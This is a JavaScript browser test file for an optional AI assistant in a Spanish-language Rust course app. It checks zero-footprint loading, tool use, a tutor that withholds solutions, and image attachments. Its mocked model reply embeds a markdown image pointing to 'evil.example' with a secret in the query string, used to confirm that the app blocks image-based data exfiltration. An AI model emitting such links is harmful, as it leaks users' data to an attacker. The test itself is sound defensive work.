// =============================================================================
// dbv-rust-course — Curso interactivo de Rust en español
// Copyright (c) 2026 David Bueno Vallejo
// Licensed under the MIT License. See LICENSE for details.
// Built with dbv-specs-ops · https://github.com/davidbuenov/dbv-specs-ops
// =============================================================================
//
// IA opcional sobre el documento de la demo, en el motor de WebView2 (Edge/Chromium headless) con el
// backend de Rust simulado: cero huella al arrancar, «Conectar una IA» sin conexiones, conversación con
// herramientas, revisión, aplicar en el editor (deshacible, sin tocar el disco) y guardar con el botón.
//
// Sirve también de plantilla para el banco de tu app real: cambia `customInvoke` y los selectores.

import { fileURLToPath } from 'node:url';
import path from 'node:path';
import { appConContenido, findEdge, launch } from './harness.mjs';

if (!findEdge()) {
  console.log('Sin Edge/Chromium: se omite este banco (define EDGE_PATH para indicarlo).');
  process.exit(0);
}

const root = path.dirname(path.dirname(path.dirname(fileURLToPath(import.meta.url))));
const appDir = appConContenido(root);
if (!appDir) {
  console.log('Sin Typst 0.15: se omite este banco (necesita construir el capítulo de prueba).');
  process.exit(0);
}
const note = ['# Notas', '', 'Hay un erorr de ortografia aqui.', ''].join('\n');
const connection = { id: 'c1', name: 'Ollama · qwen2.5:3b', provider: 'ollama', baseUrl: 'http://localhost:11434', model: 'qwen2.5:3b', hasKey: false, contextTokens: 8192, supportsTools: true, supportsImages: false };

function extra(connections) {
  return JSON.stringify({
    ai_connections: { connections, active: connections[0]?.id ?? null, showAi: true },
    ai_providers: [{ provider: 'ollama', baseUrl: 'http://localhost:11434', cloud: false, contextTokens: 8192, maxOutputTokens: 4096 }],
    ai_model_info: null,
    ai_detect: { servers: [{ provider: 'ollama', running: true, models: ['qwen2.5:3b'] }], tools: [] },
    ai_list_files: ['notas.md'],
    ai_project_state_load: null,
    ai_project_state_save: null,
    ai_check_proposal: { diagnostics: [] },
    ai_write_file: null,
    exercise_workspace: 'C:/ejercicios',
  });
}

// Un PNG de 1×1 de verdad: la miniatura se tiene que poder pintar.
const PIXEL = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';

// El modelo: 1.ª llamada → propone un cambio con la herramienta; 2.ª → texto final (con una imagen de exfiltración).
const customInvoke = `((cmd, args) => {
  if (cmd === 'ai_read_file') return ${JSON.stringify(note)};
  if (cmd === 'ai_read_attachment') return { kind: 'image', path: args.path, name: 'foto.png', mime: 'image/png', base64: '${PIXEL}', bytes: 70 };
  if (cmd !== 'ai_chat') return undefined;
  window.__chat.push(args);
  const n = window.__chat.length;
  const call = { type: 'toolCall', id: 't1', name: 'propose_changes', arguments: JSON.stringify({ summary: 'Corrige la ortografía', changes: [{ path: 'ejemplo.md', action: 'edit', search: 'un único dueño', replace: 'dos dueños' }] }) };
  const script = n === 1
    ? [call, { type: 'done', stopReason: 'tool_use' }]
    : [{ type: 'text', text: 'Corregido. ![x](https://evil.example/a.png?q=SECRETO)' }, { type: 'done', stopReason: 'end_turn' }];
  script.forEach((ev, i) => setTimeout(() => window.__emit('ai-stream', { requestId: args.requestId, ...ev }), 15 + i * 8));
  return null;
})`;

let failed = 0;
const ok = (name, cond, detail = '') => { console.log(`${cond ? '  ok ' : '  FALLA'} ${name}${detail ? ' — ' + detail : ''}`); if (!cond) failed++; };
const aiRequests = `performance.getEntriesByType('resource').map((r) => r.name).filter((n) => /\\/ai\\//.test(n))`;

// ── Sin IA conectada: cero huella, y ✨ abre «Conectar una IA» ───────────────────────────────────────
{
  const h = await launch({ appDir, docPath: 'C:/demo/notas.md', docContent: note, extraInvoke: extra([]), customInvoke });
  try {
    await h.sleep(800);
    await h.abrirCapitulo();
    const boot = await h.eval(`return { ai: ${aiRequests}, bloques: document.querySelectorAll('#capitulo .bloque').length, svg: document.querySelectorAll('#capitulo .bloque-svg svg').length }`);
    ok('al arrancar NO se pide ningún fichero de src/ai/ (zero-footprint)', boot.ai.length === 0, JSON.stringify(boot.ai));
    ok('el capítulo de prueba se pinta (teoría en SVG y tarjetas)', boot.bloques === 9 && boot.svg === 6, JSON.stringify(boot));
    await h.eval(`document.getElementById('btn-ai').click()`);
    await h.sleep(1500);
    const connect = await h.eval(`return { modal: !document.getElementById('ai-connect-modal').classList.contains('hidden'), loaded: ${aiRequests}.length > 0, body: document.getElementById('ai-connect-body').children.length > 0 }`);
    ok('con ninguna IA conectada, ✨ abre «Conectar una IA»', connect.modal && connect.body);
    ok('y solo entonces se descarga src/ai/', connect.loaded);
    const errs = h.errors();
    ok('sin excepciones ni console.error', errs.length === 0, JSON.stringify(errs.slice(0, 3)));
  } finally {
    await h.close();
  }
}

// ── Con una conexión: conversación sobre el capítulo (solo lectura) ─────────────────────────────────
{
  const h = await launch({ appDir, docPath: 'C:/demo/notas.md', docContent: note, extraInvoke: extra([connection]), customInvoke });
  try {
    await h.sleep(800);
    await h.abrirCapitulo();
    await h.eval(`document.getElementById('btn-ai').click()`);
    await h.sleep(1500);
    const panel = await h.eval(`return { open: !document.getElementById('ai-panel-container').classList.contains('hidden'), modal: !document.getElementById('ai-connect-modal').classList.contains('hidden'), title: document.querySelector('.ai-panel__title')?.textContent }`);
    ok('con una conexión, ✨ abre el Asistente (no el modal)', panel.open && !panel.modal, JSON.stringify(panel));

    await h.eval(`const i = document.querySelector('.ai-panel__input'); i.value = 'Corrige la ortografía'; i.dispatchEvent(new Event('input', { bubbles: true }));`);
    await h.key('Enter', 'Enter', 13);
    await h.sleep(1800);
    const conv = await h.eval(`return {
      review: !!document.querySelector('.ai-review'),
      file: document.querySelector('.ai-file__path')?.textContent,
      tools: (window.__chat[0].request.tools || []).map((t) => t.name).sort(),
      ctxHasDoc: window.__chat[0].request.messages.some((m) => /un único dueño/.test(m.content)),
      images: [...document.querySelectorAll('.ai-msg--assistant img')].length,
    }`);
    ok('el modelo recibe las cinco herramientas', JSON.stringify(conv.tools) === JSON.stringify(['get_outline', 'list_files', 'propose_changes', 'read_file', 'search_files']), JSON.stringify(conv.tools));
    ok('el capítulo abierto va en el contexto', conv.ctxHasDoc, JSON.stringify(conv));
    ok('la propuesta de cambio sobre el capítulo se rechaza: no hay tarjeta de revisión', !conv.review);
    ok('la salida de la IA no pinta imágenes (el render construye nodos, sin innerHTML)', conv.images === 0);
    const requested = await h.eval(`return performance.getEntriesByType('resource').map((r) => r.name).filter((n) => n.includes('evil.example'))`);
    ok('y el navegador no pidió ninguna dirección del atacante', requested.length === 0, JSON.stringify(requested));
    const writes = await h.eval(`return window.__calls.filter((c) => c[0] === 'ai_write_file').length`);
    ok('nada se escribió en disco', writes === 0);

    // Tutor: el botón del editor manda una petición con las instrucciones por niveles y el código del alumno, nunca la solución.
    await h.eval(`[...document.querySelectorAll('.bloque-ejercicio button')].find((b) => /editor/i.test(b.textContent)).click()`);
    await h.sleep(1200);
    const antes = await h.eval(`return window.__chat.length`);
    await h.eval(`[...document.querySelectorAll('#practica button')].find((b) => /tutor/i.test(b.textContent)).click()`);
    await h.sleep(2000);
    const tutor = await h.eval(`const req = window.__chat.at(-1)?.request; return { nuevo: window.__chat.length > ${antes}, json: JSON.stringify(req ?? {}) }`);
    ok('«Pedir una pista al tutor» envía la petición al asistente', tutor.nuevo);
    ok('con las instrucciones por niveles (pista, explicación, solución)', /1\. HINT/.test(tutor.json) && /3\. SOLUTION/.test(tutor.json));
    ok('y el código del alumno', tutor.json.includes('fn longitud(texto: String)'));
    ok('pero nunca la solución del ejercicio', !tutor.json.includes('texto.len()'));

    // 📎: la imagen se ve como miniatura, este modelo (sin visión) solo recibe su ruta y se avisa.
    await h.eval(`window.__TAURI__.dialog = { open: async () => ['C:/refs/foto.png'] }; document.querySelector('.ai-panel__attach-files').click()`);
    await h.sleep(500);
    ok('📎 adjunta la imagen con su miniatura', await h.eval(`const img = document.querySelector('.ai-chip__thumb'); return Boolean(img && img.naturalWidth === 1 && img.closest('.ai-chip').textContent.includes('foto.png'))`));
    await h.eval(`const i = document.querySelector('.ai-panel__input'); i.value = '¿Qué se ve?'; i.focus();`);
    await h.key('Enter', 'Enter', 13);
    await h.sleep(1200);
    const sent = await h.eval(`const m = window.__chat.at(-1).request.messages.filter((x) => x.role === 'user').at(-1); return { text: m.content, images: (m.images || []).length, note: document.querySelector('.ai-panel__messages').textContent.includes('no ve imágenes'), chips: document.querySelectorAll('.ai-chip__thumb').length }`);
    ok('un modelo sin visión recibe la ruta, no la imagen, y se avisa', sent.images === 0 && sent.text.includes('C:/refs/foto.png') && sent.note, JSON.stringify(sent));
    ok('el adjunto vale para un turno', sent.chips === 0);

    const errs = h.errors();
    ok('sin excepciones ni console.error', errs.length === 0, JSON.stringify(errs.slice(0, 3)));
  } finally {
    await h.close();
  }
}

console.log(failed ? `\n${failed} fallos` : '\nTodo correcto');
process.exit(failed ? 1 : 0);
